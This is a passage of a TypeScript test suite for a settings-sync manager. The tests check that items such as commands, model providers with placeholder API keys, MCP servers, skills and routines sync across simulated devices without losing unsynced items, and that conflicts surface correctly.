      [`codex~work:${name}-work`]: 'balanced',
      [`codex~${name}:${name}-only`]: 'fast',
    } as Record<string, CustomModelTier>,
  })

  it.each([
    ['from A to B', false],
    ['from B to A', true],
  ])('takes changes and clears but keeps its own items, %s', async (_, reversed) => {
    const { a, b } = await syncedPair()
    const [from, to] = reversed ? [b, a] : [a, b]
    const mine = ownItems('from')
    const theirs = ownItems('to')
    from.set({ ...MODELS, ...mine.models }, { ...TIERS, ...mine.tiers })
    to.set({ ...MODELS, ...theirs.models }, { ...TIERS, ...theirs.tiers })
    expect((await from.sync()).pushed).toBe(0)
    expect((await to.sync()).pushed).toBe(0)

    const settled = async (
      models: Record<string, string[]>,
      tiers: Record<string, CustomModelTier>,
    ) => {
      from.set({ ...models, ...mine.models }, { ...tiers, ...mine.tiers })
      await from.sync()
      await to.sync()
      expect((await to.sync()).pushed).toBe(0)
      expect((await from.sync()).pushed).toBe(0)
      expect(to.workflow().customModels).toEqual({ ...models, ...theirs.models })
      expect(to.workflow().customModelTiers).toEqual({ ...tiers, ...theirs.tiers })
      expect(from.workflow().customModels).toEqual({ ...models, ...mine.models })
      expect(from.workflow().customModelTiers).toEqual({ ...tiers, ...mine.tiers })
    }
    // A change that also drops one agent, then a clear of all that syncs.
    await settled({ codex: ['gpt-a', 'gpt-b'] }, { 'codex:gpt-b': 'strong' })
    await settled({}, {})
  })

  it('keeps its own items beside a device that still replaces the whole setting', async () => {
    const { a, b } = await syncedPair({ oldB: true })
    const mine = ownItems('new')
    const old = ownItems('old')
    a.set({ ...MODELS, ...mine.models }, { ...TIERS, ...mine.tiers })
    b.set({ codex: ['gpt-b'], ...old.models }, { ...old.tiers })
    await b.sync()
    await a.sync()
    expect(a.workflow().customModels).toEqual({ codex: ['gpt-b'], ...mine.models })
    expect(a.workflow().customModelTiers).toEqual(mine.tiers)

    // The old device still loses its own, which must not reach this one.
    a.set({ codex: ['gpt-c'], ...mine.models }, { ...mine.tiers })
    await a.sync()
    await b.sync()
    expect(b.workflow().customModels).toEqual({ codex: ['gpt-c'] })
    expect((await b.sync()).pushed).toBe(0)
    b.set({}, {})
    await b.sync()
    await a.sync()
    expect(a.workflow().customModels).toEqual(mine.models)
    expect(a.workflow().customModelTiers).toEqual(mine.tiers)
  })

  it('keeps added agents in the agent lists of MCP servers and skills', async () => {
    const { a, b } = await syncedPair()
    const server = (agents: MarketServer['agents']): MarketServer => ({
      id: 'manual:7f3b1a52-6c1e-4b7e-9d43-2f5a8c0e9200',
      name: 'docs',
      title: 'Docs',
      source: 'manual',
      version: null,
      spec: {
        type: 'http',
        transport: 'streamable-http',
        url: 'https://docs.example.com/mcp',
        headers: [],
      },
      agents,
      on: true,
    })
    const skill = (agents: MarketSkill['agents']): MarketSkill => ({
      id: 'github:owner/repo',
      name: 'review',
      description: 'Reviews',
      source: 'github',
      origin: 'https://github.com/owner/repo',
      version: null,
      agents,
      on: true,
    })
    const set = (device: typeof a, agents: AgentId[]) =>
      device.settings.update({
        mcp: { kettu: { off: agents } },
        marketplace: { mcp: [server(agents)], skills: [skill(agents)] },
      })
    const lists = (device: typeof a) => {
      const { mcp, marketplace } = device.settings.get()
      return [mcp.kettu.off, marketplace.mcp[0]?.agents, marketplace.skills[0]?.agents]
    }
    const all = (agents: AgentId[]) => [agents, agents, agents]

    set(a, ['codex'])
    await a.sync()
    await b.sync()
    expect(lists(b)).toEqual(all(['codex']))

    set(b, ['codex', 'codex~work'])
    expect((await b.sync()).pushed).toBe(0)
    set(a, ['claude-code', 'codex~home'])
    await a.sync()
    await b.sync()
    expect(lists(b)).toEqual(all(['claude-code', 'codex~work']))

    set(b, ['codex~work'])
    await b.sync()
    await a.sync()
    expect(lists(a)).toEqual(all(['codex~home']))
    expect((await a.sync()).pushed).toBe(0)
  })
})

describe('ConfigSyncManager never loses items that were not synced (#9136, #9137)', () => {
  const COMMAND = 'command:deploy'
  const PROVIDER = 'model-provider:openai'
  const PROVIDER_KEY = 'provider-key:openai'

  /** Refuses `If-Match` on a deleted item, and lets a test act just before an upload arrives. */
  class RacingVault extends FakeSyncVaultServer {
    beforePut: (() => Promise<void>) | null = null

    override async put(params: Parameters<FakeSyncVaultServer['put']>[0]): Promise<SyncPutResult> {
      const race = this.beforePut
      this.beforePut = null
      await race?.()
      const existing = this.store.get(`${params.domain}\0${params.itemId}`)
      if (params.ifMatch && existing?.deleted) {
        return { ok: false, reason: 'etag_mismatch', currentEtag: existing.etag }
      }
      return super.put(params)
    }

    remove(domain: ConfigSyncDomain, itemId: string): Promise<SyncDeleteResult> {
      return this.delete({
        domain,
        itemId: encodeSyncItemId(itemId),
        vaultGeneration: this.vaultGeneration,
      })
    }

    stored(domain: ConfigSyncDomain, itemId: string) {
      return this.store.get(`${domain}\0${encodeSyncItemId(itemId)}`)
    }
  }

  function setup() {
    const vault = new RacingVault('kettu-cloud')
    let clock = 1_709_000_000_000
    let recoveryCode: string | null = null
    const device = async (
      deviceId: string,
      enabledDomains: ConfigSyncDomain[] = ['commands-roles', 'optional', 'secrets'],
      optionalDomains: Partial<SyncOptionalDomains> = { modelProviders: true },
    ) => {
      const adapter = new InMemoryHostAdapter()
      const keyStore = new InMemorySyncKeyStore()
      const manager = new ConfigSyncManager({
        accountId: 'acc-9136',
        deviceId,
        dataDir: await makeTempDir(`kettu-sync-9136-${deviceId}-`),
        keyStore,
        backend: vault,
        adapter,
        enabledDomains,
        optionalDomains,
        requireExecutableGate: false,
        now: () => (clock += 100),
      })
      if (recoveryCode === null) recoveryCode = (await manager.initializeNewKey()).recoveryCode
      else await manager.importRecoveryCode(recoveryCode)
      return {
        adapter,
        keyStore,
        manager,
        write: (content: string) =>
          adapter.commandsRoles.set(COMMAND, {
            id: 'deploy',
            kind: 'command',
            name: 'deploy',
            content,
          }),
        read: () => adapter.commandsRoles.get(COMMAND)?.content,
        addProvider: (url: string, apiKey?: string) => {
          adapter.modelProviders.set('openai', makeProvider(url))
          if (apiKey) adapter.secretsVault = { providerKeys: { openai: apiKey } }
        },
        keys: () => adapter.secretsVault?.providerKeys ?? {},
        deletes: () => adapter.appliedBatches.flatMap((batch) => batch.deletes),
        sync: async () => {
          const result = await manager.sync()
          expect(result.error).toBeUndefined()
          expect(result.status).toBe('ok')
          return result
        },
      }
    }
    return { vault, device }
  }

  /** Another computer's earlier version sends an item back without the fields it does not know. */
  async function sendBackWithout(
    from: { keyStore: InMemorySyncKeyStore },
    vault: RacingVault,
    domain: ConfigSyncDomain,
    logicalId: string,
    unknown: readonly string[],
    change?: (value: Record<string, unknown>) => void,
  ): Promise<void> {
    const { masterKey } = (await from.keyStore.loadKey('acc-9136'))!
    const stored = vault.stored(domain, logicalId)!
    const { schemaVersion, itemId } = stored
    const at = { masterKey, accountId: 'acc-9136', domain, schemaVersion, itemId }
    const payload = decryptSyncJson<{ value: Record<string, unknown>; lamport: number }>({
      ...at,
      ciphertext: stored.ciphertext!,
    })
    for (const field of unknown) {
      expect(payload.value).toHaveProperty(field)
      delete payload.value[field]
    }
    change?.(payload.value)
    const { vaultGeneration } = vault
    const { ciphertext } = encryptSyncJson({
      ...at,
      vaultGeneration,
      payload: { ...payload, lamport: payload.lamport + 1, deviceId: 'dev_old' },
    })
    const put = await vault.put({
      domain,
      itemId,
      schemaVersion,
      vaultGeneration,
      ciphertext,
      deviceId: 'dev_old',
      ifMatch: stored.etag,
    })
    expect(put.ok).toBe(true)
  }

  function makeProvider(url: string): ModelProvider {
    return {
      id: 'openai',
      name: 'OpenAI',
      icon: 'openai',
      kind: 'preset',
      presetId: 'openai',
      followPresetUpdates: true,
      endpoints: { chat: url },
      authKind: 'bearer',
      headers: {},
      currency: null,
      budget: null,
      models: [],
    } as unknown as ModelProvider
  }

  it('keeps a local item on the first sync when the cloud holds its deletion', async () => {
    const { vault, device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    a.write('from A')
    await a.sync()
    a.adapter.commandsRoles.clear()
    await a.sync()
    expect(vault.stored('commands-roles', COMMAND)?.deleted).toBe(true)

    b.write('from B')
    const first = await b.sync()
    expect(b.read()).toBe('from B')
    expect(b.deletes()).toEqual([])
    expect(first.conflicts).toHaveLength(1)
    expect(first.conflicts[0]).toMatchObject({
      itemId: COMMAND,
      localValue: { content: 'from B' },
      remoteValue: null,
      remoteChecksum: 'deleted',
    })

    // It waits for the user, and keeping it uploads it again.
    await b.sync()
    expect(b.read()).toBe('from B')
    expect(await b.manager.listConflicts()).toHaveLength(1)
    await b.manager.resolveConflict(first.conflicts[0]!.id, 'local')
    await b.sync()
    expect(vault.stored('commands-roles', COMMAND)?.deleted).toBe(false)
    expect(b.read()).toBe('from B')
  })

  it('keeps an item created after the last sync when the cloud deleted its namesake', async () => {
    const { device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    await a.sync()
    await b.sync()
    a.write('from A')
    await a.sync()
    a.adapter.commandsRoles.clear()
    await a.sync()

    b.write('from B')
    const result = await b.sync()
    expect(b.read()).toBe('from B')
    expect(b.deletes()).toEqual([])
    expect(result.conflicts).toHaveLength(1)
  })

  it('keeps items of a kind whose sync was turned on later', async () => {
    const { device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b', ['themes'])
    a.write('from A')
    await a.sync()
    a.adapter.commandsRoles.clear()
    await a.sync()

    b.write('from B')
    await b.sync()
    b.manager.updateDomainConfig(['themes', 'commands-roles'], {
      botPersonas: false,
      routines: false,
      sshBookmarks: false,
      modelProviders: false,
    })
    const result = await b.sync()
    expect(b.read()).toBe('from B')
    expect(b.deletes()).toEqual([])
    expect(result.conflicts).toHaveLength(1)
  })

  it('leaves an item alone that is only on disk because it cannot be synced', async () => {
    const { device } = setup()
    const a = await device('dev_a')
    const deleted = await device('dev_b')
    const live = await device('dev_c')
    const unsyncable =
      '-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQ==\n-----END PRIVATE KEY-----'

    a.write('from A')
    await a.sync()
    live.write(unsyncable)
    await live.sync()
    await live.sync()
    expect(live.read()).toBe(unsyncable)

    a.adapter.commandsRoles.clear()
    await a.sync()
    deleted.write(unsyncable)
    await deleted.sync()
    await deleted.sync()
    await live.sync()
    expect(deleted.read()).toBe(unsyncable)
    expect(deleted.deletes()).toEqual([])
    expect(live.read()).toBe(unsyncable)
    expect(live.deletes()).toEqual([])
  })

  it('keeps an unsynced model provider and its key when the cloud holds a deletion', async () => {
    const { device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    a.addProvider('https://a.example.com/v1', 'key-a-000000000001')
    await a.sync()
    a.adapter.modelProviders.clear()
    a.adapter.secretsVault = {}
    await a.sync()

    b.addProvider('https://b.example.com/v1', 'key-b-000000000001')
    const result = await b.sync()
    await b.sync()
    expect([...b.adapter.modelProviders.keys()]).toEqual(['openai'])
    expect(b.keys()).toEqual({ openai: 'key-b-000000000001' })
    expect(b.deletes()).toEqual([])
    expect(result.conflicts.map((c) => c.itemId).sort()).toEqual([PROVIDER, PROVIDER_KEY])
  })

  it('still deletes items that were synced and not changed', async () => {
    const { device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    a.write('shared')
    a.addProvider('https://a.example.com/v1', 'key-a-000000000001')
    await a.sync()
    await b.sync()
    expect(b.read()).toBe('shared')
    expect(b.keys()).toEqual({ openai: 'key-a-000000000001' })

    a.adapter.commandsRoles.clear()
    a.adapter.modelProviders.clear()
    a.adapter.secretsVault = {}
    await a.sync()
    const result = await b.sync()
    expect(result.conflicts).toEqual([])
    expect(b.read()).toBeUndefined()
    expect(b.adapter.modelProviders.size).toBe(0)
    expect(b.keys()).toEqual({})
  })

  it('asks before a deleted provider takes a key along that was never synced', async () => {
    const { device } = setup()
    const a = await device('dev_a', ['optional'])
    const b = await device('dev_b', ['optional'])
    a.addProvider('https://a.example.com/v1')
    await a.sync()
    await b.sync()
    b.adapter.secretsVault = { providerKeys: { openai: 'key-b-000000000001' } }
    await b.sync()

    a.adapter.modelProviders.clear()
    await a.sync()
    const result = await b.sync()
    expect(b.keys()).toEqual({ openai: 'key-b-000000000001' })
    expect(b.adapter.modelProviders.has('openai')).toBe(true)
    expect(result.conflicts.map((c) => c.itemId)).toEqual([PROVIDER])
  })

  it('asks instead of overwriting a different local item on the first sync', async () => {
    const { vault, device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    const same = await device('dev_c')
    a.write('from A')
    await a.sync()

    b.write('from B')
    const result = await b.sync()
    expect(b.read()).toBe('from B')
    expect(result.conflicts).toHaveLength(1)
    expect(result.conflicts[0]).toMatchObject({
      localValue: { content: 'from B' },
      remoteValue: { content: 'from A' },
    })

    const revision = vault.stored('commands-roles', COMMAND)?.revision
    same.write('from A')
    expect((await same.sync()).conflicts).toEqual([])
    expect(vault.stored('commands-roles', COMMAND)?.revision).toBe(revision)
  })

  it('keeps two different providers that share an id, each with its own key', async () => {
    const { device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    a.addProvider('https://a.example.com/v1', 'key-a-000000000001')
    await a.sync()

    b.addProvider('https://b.example.com/v1', 'key-b-000000000001')
    const result = await b.sync()
    expect(result.conflicts).toEqual([])
    await a.sync()
    for (const { adapter, keys } of [a, b]) {
      expect(adapter.modelProviders.size).toBe(2)
      const moved = [...adapter.modelProviders.keys()].find((id) => id !== 'openai')!
      expect(moved).toMatch(/^openai-[a-z0-9]+$/)
      expect(adapter.modelProviders.get('openai')?.endpoints.chat).toBe('https://a.example.com/v1')
      expect(adapter.modelProviders.get(moved)?.endpoints.chat).toBe('https://b.example.com/v1')
      expect(keys()).toEqual({ openai: 'key-a-000000000001', [moved]: 'key-b-000000000001' })
    }
    const settled = await b.sync()
    expect(settled.pushed + settled.deleted).toBe(0)
  })

  it('syncs what a provider keeps about its address, and settles with earlier versions (#9080)', async () => {
    const { vault, device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    const url = 'https://proxy.example.com/v1'
    const key = 'key-a-000000000001'
    a.adapter.modelProviders.set('openai', {
      ...makeProvider(url),
      endpointsModified: true,
      routeId: 'cn',
    })
    a.adapter.secretsVault = {
      providerKeys: { openai: key },
      providerKeyAddresses: { openai: [url] },
    }
    await a.sync()
    await b.sync()
    expect(b.adapter.modelProviders.get('openai')).toMatchObject({
      endpointsModified: true,
      routeId: 'cn',
    })
    expect(b.adapter.secretsVault?.providerKeyAddresses).toEqual({ openai: [url] })

    // 0.1.94 and earlier send both items back without the fields they do not know.
    const later = ['modelEdits', 'endpointsModified', 'routeId']
    await sendBackWithout(a, vault, 'optional', PROVIDER, later)
    await sendBackWithout(a, vault, 'secrets', PROVIDER_KEY, ['addresses'])
    for (const each of [a, b, a, b]) {
      expect(await each.sync()).toMatchObject({ conflicts: [], pushed: 0 })
      expect(each.adapter.secretsVault?.providerKeyAddresses).toEqual({ openai: [url] })
    }

    // On a first sync the same provider is not taken for another one either.
    const c = await device('dev_c')
    c.addProvider(url, key)
    c.adapter.secretsVault!.providerKeyAddresses = { openai: [url] }
    expect((await c.sync()).conflicts).toEqual([])
    expect([...c.adapter.modelProviders.keys()]).toEqual(['openai'])
  })

  it('settles with earlier versions about edited models, and keeps every edit (#10158)', async () => {
    const { vault, device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    const edited: ProviderModel = {
      id: 'sample',
      name: 'Mine',
      contextWindow: 128_000,
      price: null,
      priceCleared: true,
      enabled: true,
      source: 'synced',
      userModified: true,
      edits: { name: true, price: true },
      reported: { name: 'Sample' },
    }
    const url = 'https://proxy.example.com/v1'
    a.adapter.modelProviders.set('openai', {
      ...makeProvider(url),
      endpointsModified: true,
      routeId: 'cn',
      models: [edited],
    })
    await a.sync()
    await b.sync()
    const kept = { name: 'Mine', price: null, priceCleared: true, edits: edited.edits }
    const model = (on: typeof a) => on.adapter.modelProviders.get('openai')?.models[0]
    expect(model(b)).toMatchObject(kept)

    // What 0.1.99, 0.1.97 and 0.1.94 send back.
    const dropped = [['modelEdits'], ['models'], ['endpointsModified', 'routeId']]
    for (const [index, fields] of dropped.entries()) {
      await sendBackWithout(
        a,
        vault,
        'optional',
        PROVIDER,
        index === 1 ? [] : fields,
        index === 1
          ? (value) => delete (value.models as ProviderModel[])[0]!.priceCleared
          : undefined,
      )
      for (const each of [a, b, a, b]) {
        expect(await each.sync()).toMatchObject({ conflicts: [], pushed: 0 })
        expect(model(each)).toMatchObject(kept)
      }
    }

    // One whose own listing put the provider's name over the edit gets the edit again, once.
    await sendBackWithout(a, vault, 'optional', PROVIDER, [], (value) => {
      ;(value.models as ProviderModel[])[0]!.name = 'Sample'
    })
    for (const each of [a, b, a, b]) expect((await each.sync()).conflicts).toEqual([])
    for (const each of [a, b]) {
      expect(await each.sync()).toMatchObject({ conflicts: [], pushed: 0 })
      expect(model(each)).toMatchObject(kept)
    }
  })

  it('settles when an earlier version sends a routine that keeps all back (#9640)', async () => {
    const { vault, device } = setup()
    const a = await device('dev_a', ['optional'], { routines: true })
    const b = await device('dev_b', ['optional'], { routines: true })
    const id = 'routine:r-0123456789ab'
    a.adapter.routines.set(id, {
      id: 'r-0123456789ab',
      name: 'Check',
      prompt: 'Check the dependencies',
      agentId: 'claude-code',
      projectPath: null,
      options: [],
      trigger: { kind: 'schedule', schedule: { kind: 'weekly', days: [1], time: '09:00' } },
      scope: { level: 'read', web: false },
      timeLimitMinutes: 60,
      keptRunSessions: 200,
      keepAllRunSessions: true,
      enabled: true,
      createdAt: 1,
      updatedAt: 1,
      checkedThrough: 1,
    })
    await a.sync()
    await b.sync()
    expect(b.adapter.routines.get(id)).toMatchObject({
      keptRunSessions: 200,
      keepAllRunSessions: true,
    })
    await sendBackWithout(a, vault, 'optional', id, ['keepAllRunSessions', 'hold'])
    for (const each of [a, b, a, b]) {
      expect(await each.sync()).toMatchObject({ conflicts: [], pushed: 0 })
      expect(each.adapter.routines.get(id)?.keepAllRunSessions).toBe(true)
    }
  })

  it('asks about a provider that shares an id when it cannot be moved', async () => {
    const { device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    a.addProvider('https://a.example.com/v1', 'key-a-000000000001')
    await a.sync()

    b.addProvider('https://b.example.com/v1', 'key-b-000000000001')
    b.adapter.failProviderMove = true
    const result = await b.sync()
    expect(result.conflicts.map((c) => c.itemId).sort()).toEqual([PROVIDER, PROVIDER_KEY])
    expect(b.adapter.modelProviders.get('openai')?.endpoints.chat).toBe('https://b.example.com/v1')
    expect(b.keys()).toEqual({ openai: 'key-b-000000000001' })
  })

  it.each(['first', 'again'])(
    'takes an item another device created again as "%s"',
    async (text) => {
      const { vault, device } = setup()
      const a = await device('dev_a')
      const b = await device('dev_b')
      a.write('first')
      await a.sync()
      await b.sync()
      a.adapter.commandsRoles.clear()
      await a.sync()
      // Local edits put B's clock far ahead of A's.
      for (let i = 0; i < 5; i++) {
        b.adapter.commandsRoles.set('command:other', {
          id: 'other',
          kind: 'command',
          name: 'other',
          content: `edit ${i}`,
        })
        await b.sync()
      }
      a.write(text)
      await a.sync()
      expect((await b.sync()).conflicts).toEqual([])
      await b.sync()
      expect(b.read()).toBe(text)
      expect(vault.stored('commands-roles', COMMAND)?.deleted).toBe(false)
      await a.sync()
      expect(a.read()).toBe(text)
    },
  )

  it('keeps a local edit and asks when the upload finds the item deleted', async () => {
    const { vault, device } = setup()
    const b = await device('dev_b')
    b.write('v1')
    await b.sync()
    b.write('v2')
    vault.beforePut = async () => void (await vault.remove('commands-roles', COMMAND))
    const result = await b.sync()
    expect(result.conflicts).toHaveLength(1)
    expect(result.conflicts[0]).toMatchObject({
      localValue: { content: 'v2' },
      remoteValue: null,
      remoteChecksum: 'deleted',
    })
    expect(vault.stored('commands-roles', COMMAND)?.deleted).toBe(true)
    expect(b.read()).toBe('v2')

    await b.sync()
    expect(await b.manager.listConflicts()).toHaveLength(1)
    await b.manager.resolveConflict(result.conflicts[0]!.id, 'local')
    await b.sync()
    expect(vault.stored('commands-roles', COMMAND)?.deleted).toBe(false)
  })

  it('deletes an unchanged item when the upload finds it deleted', async () => {
    const { vault, device } = setup()
    const b = await device('dev_b')
    b.write('v1')
    await b.sync()
    // An edit that never reached the cloud and was undone leaves an unchanged item to upload.
    b.write('v2')
    vault.beforePut = async () => {
      throw new Error('offline')
    }
    expect((await b.manager.sync()).status).toBe('error')
    b.write('v1')
    vault.beforePut = async () => void (await vault.remove('commands-roles', COMMAND))
    const result = await b.sync()
    expect(result.conflicts).toEqual([])
    expect(result.backupCreated).not.toBeNull()
    expect(b.read()).toBeUndefined()
    await b.sync()
    expect(b.read()).toBeUndefined()
    expect(vault.stored('commands-roles', COMMAND)?.deleted).toBe(true)
  })

  it('uploads an item created again after its deletion was applied here', async () => {
    const { vault, device } = setup()
    const a = await device('dev_a')
    const b = await device('dev_b')
    a.write('v1')
    await a.sync()
    await b.sync()
    a.adapter.commandsRoles.clear()
    await a.sync()
    await b.sync()
    expect(b.read()).toBeUndefined()

    b.write('again')
    const result = await b.sync()
    expect(result.conflicts).toEqual([])
    expect(result.pushed).toBe(1)
    expect(b.read()).toBe('again')
    expect(vault.stored('commands-roles', COMMAND)?.deleted).toBe(false)
  })

  it('converges without wiping newer LATER_FIELDS and surfaces conflicts on concurrent LATER_FIELDS edits (#11620)', async () => {
    const { vault, device } = setup()
    const a = await device('dev_a', ['optional', 'secrets'], {
      modelProviders: true,
      routines: true,
    })
    const b = await device('dev_b', ['optional', 'secrets'], {
      modelProviders: true,
      routines: true,
    })
    const url = 'https://proxy.example.com/v1'
    const key = 'key-a-000000000001'
    const routineId = 'routine:r-0123456789ab'
    const makeRoutine = (overrides: Partial<Routine> = {}): Routine => ({
      id: 'r-0123456789ab',
      name: 'Check',
      prompt: 'Check the dependencies',
      agentId: 'claude-code',
      projectPath: null,
      options: [],
      trigger: { kind: 'schedule', schedule: { kind: 'weekly', days: [1], time: '09:00' } },
      scope: { level: 'read', web: false },
      timeLimitMinutes: 60,
      keptRunSessions: 200,
      keepAllRunSessions: false,
      enabled: true,
      createdAt: 1,
      updatedAt: 1,
      checkedThrough: 1,
      ...overrides,
    })
    const editedModel: ProviderModel = {
      id: 'sample',
      name: 'Mine',
      contextWindow: 128_000,
      price: null,
      priceCleared: true,
      enabled: true,
      source: 'synced',
      userModified: true,
      edits: { name: true, price: true },
      reported: { name: 'Sample' },
    }

    // 1. Seed cloud with older-client forms (no LATER_FIELDS), then sync a newer device holding them.
    a.adapter.modelProviders.set('openai', {
      ...makeProvider(url),
      endpointsModified: true,
      routeId: 'cn',
      models: [editedModel],
    })
    a.adapter.secretsVault = {
      providerKeys: { openai: key },
      providerKeyAddresses: { openai: [url] },
    }
    a.adapter.routines.set(
      routineId,
      makeRoutine({ keepAllRunSessions: true, hold: { outside: true, level: 'read' } }),
    )
    await a.sync()
    await sendBackWithout(
      a,
      vault,
      'optional',
      PROVIDER,
      ['modelEdits', 'endpointsModified', 'routeId'],
      (v) => {
        delete (v.models as ProviderModel[])[0]!.priceCleared
      },
    )
    await sendBackWithout(a, vault, 'secrets', PROVIDER_KEY, ['addresses'])
    await sendBackWithout(a, vault, 'optional', routineId, ['keepAllRunSessions', 'hold'])

    // Device C joins with all newer LATER_FIELDS while cloud holds the older-client subset.
    const c = await device('dev_c', ['optional', 'secrets'], {
      modelProviders: true,
      routines: true,
    })
    c.adapter.modelProviders.set('openai', {
      ...makeProvider(url),
      endpointsModified: true,
      routeId: 'cn',
      models: [editedModel],
    })
    c.adapter.secretsVault = {
      providerKeys: { openai: key },
      providerKeyAddresses: { openai: [url] },
    }
    c.adapter.routines.set(
      routineId,
      makeRoutine({ keepAllRunSessions: true, hold: { outside: true, level: 'read' } }),
    )

    const cSync = await c.sync()
    expect(cSync.conflicts).toEqual([])
    expect(c.adapter.modelProviders.get('openai')).toMatchObject({
      endpointsModified: true,
      routeId: 'cn',
    })
    expect(c.adapter.modelProviders.get('openai')?.models[0]).toMatchObject({
      priceCleared: true,
      edits: editedModel.edits,
    })
    expect(c.adapter.secretsVault?.providerKeyAddresses).toEqual({ openai: [url] })
    expect(c.adapter.routines.get(routineId)).toMatchObject({
      keepAllRunSessions: true,
      hold: { outside: true, level: 'read' },
    })

    // Device B (empty) and Device A converge to Device C's newer fields with zero oscillation.
    await b.sync()
    await a.sync()
    for (const each of [a, b, c]) {
      expect(await each.sync()).toMatchObject({ conflicts: [], pushed: 0 })
      expect(each.adapter.modelProviders.get('openai')).toMatchObject({
        endpointsModified: true,
        routeId: 'cn',
      })
      expect(each.adapter.secretsVault?.providerKeyAddresses).toEqual({ openai: [url] })
      expect(each.adapter.routines.get(routineId)).toMatchObject({
        keepAllRunSessions: true,
        hold: { outside: true, level: 'read' },
      })
    }

    // 2. Concurrent edits on LATER_FIELDS across two new devices surface conflicts instead of silent overwrite.
    a.adapter.modelProviders.set('openai', {
      ...a.adapter.modelProviders.get('openai')!,
      routeId: 'us',
    })
    a.adapter.secretsVault = {
      providerKeys: { openai: key },
      providerKeyAddresses: { openai: ['https://a.example.com/v1'] },
    }
    a.adapter.routines.set(
      routineId,
      makeRoutine({ keepAllRunSessions: false, hold: { outside: true, level: 'read' } }),
    )

    b.adapter.modelProviders.set('openai', {
      ...b.adapter.modelProviders.get('openai')!,
      routeId: 'eu',
    })
    b.adapter.secretsVault = {
      providerKeys: { openai: key },
      providerKeyAddresses: { openai: ['https://b.example.com/v1'] },
    }
    b.adapter.routines.set(
      routineId,
      makeRoutine({ keepAllRunSessions: true, hold: { outside: false, level: 'write' } }),
    )

    await a.sync()
    const bConflictSync = await b.sync()
    expect(bConflictSync.conflicts.map((conflict) => conflict.itemId).sort()).toEqual([
      PROVIDER,
      PROVIDER_KEY,
      routineId,
    ])
    // Local edits on Device B were preserved while waiting for conflict resolution.
    expect(b.adapter.modelProviders.get('openai')?.routeId).toBe('eu')
    expect(b.adapter.secretsVault?.providerKeyAddresses).toEqual({
      openai: ['https://b.example.com/v1'],
    })
    expect(b.adapter.routines.get(routineId)).toMatchObject({
      keepAllRunSessions: true,
      hold: { outside: false, level: 'write' },
    })

    // Resolve all conflicts on Device B in favor of local and confirm both devices converge cleanly.
    for (const conflict of bConflictSync.conflicts) {
      await b.manager.resolveConflict(conflict.id, 'local')
    }
    await b.sync()
    await a.sync()
    for (const each of [a, b]) {
      expect(await each.sync()).toMatchObject({ conflicts: [], pushed: 0 })
      expect(each.adapter.modelProviders.get('openai')?.routeId).toBe('eu')
      expect(each.adapter.secretsVault?.providerKeyAddresses).toEqual({
        openai: ['https://b.example.com/v1'],
      })
      expect(each.adapter.routines.get(routineId)).toMatchObject({
        keepAllRunSessions: true,
        hold: { outside: false, level: 'write' },
      })
    }
  })

  it('deduplicates skipped local/dev plugin warnings across syncs (#13365)', async () => {
    const adapter = new InMemoryHostAdapter()
    const warnings: string[] = []
    const localPlugin = (id: string) =>
      ({ id, source: { kind: 'local' }, development: true }) as unknown as InstalledKettuPlugin
    adapter.plugins.set('local:a', localPlugin('p-local-a'))
    adapter.plugins.set('local:a-dup', localPlugin('p-local-a'))
    const manager = new ConfigSyncManager({
      accountId: 'acc-13365',
      deviceId: 'dev-a',
      dataDir: await makeTempDir('kettu-sync-13365-'),
      keyStore: new InMemorySyncKeyStore(),
      backend: new FakeSyncVaultServer('kettu-cloud'),
      adapter,
      enabledDomains: ['plugins'],
      requireExecutableGate: false,
      log: { warn: (msg) => warnings.push(msg) },
    })
    await manager.initializeNewKey()
    await manager.sync()
    adapter.plugins.set('local:b', localPlugin('p-local-b'))
    await manager.sync()
    expect(warnings.filter((w) => w.includes('p-local-a'))).toHaveLength(1)
    expect(warnings.filter((w) => w.includes('p-local-b'))).toHaveLength(1)
    adapter.plugins.clear()
    await manager.sync()
    adapter.plugins.set('local:a', localPlugin('p-local-a'))
    await manager.sync()
    expect(warnings.filter((w) => w.includes('p-local-a'))).toHaveLength(2)
  })
})
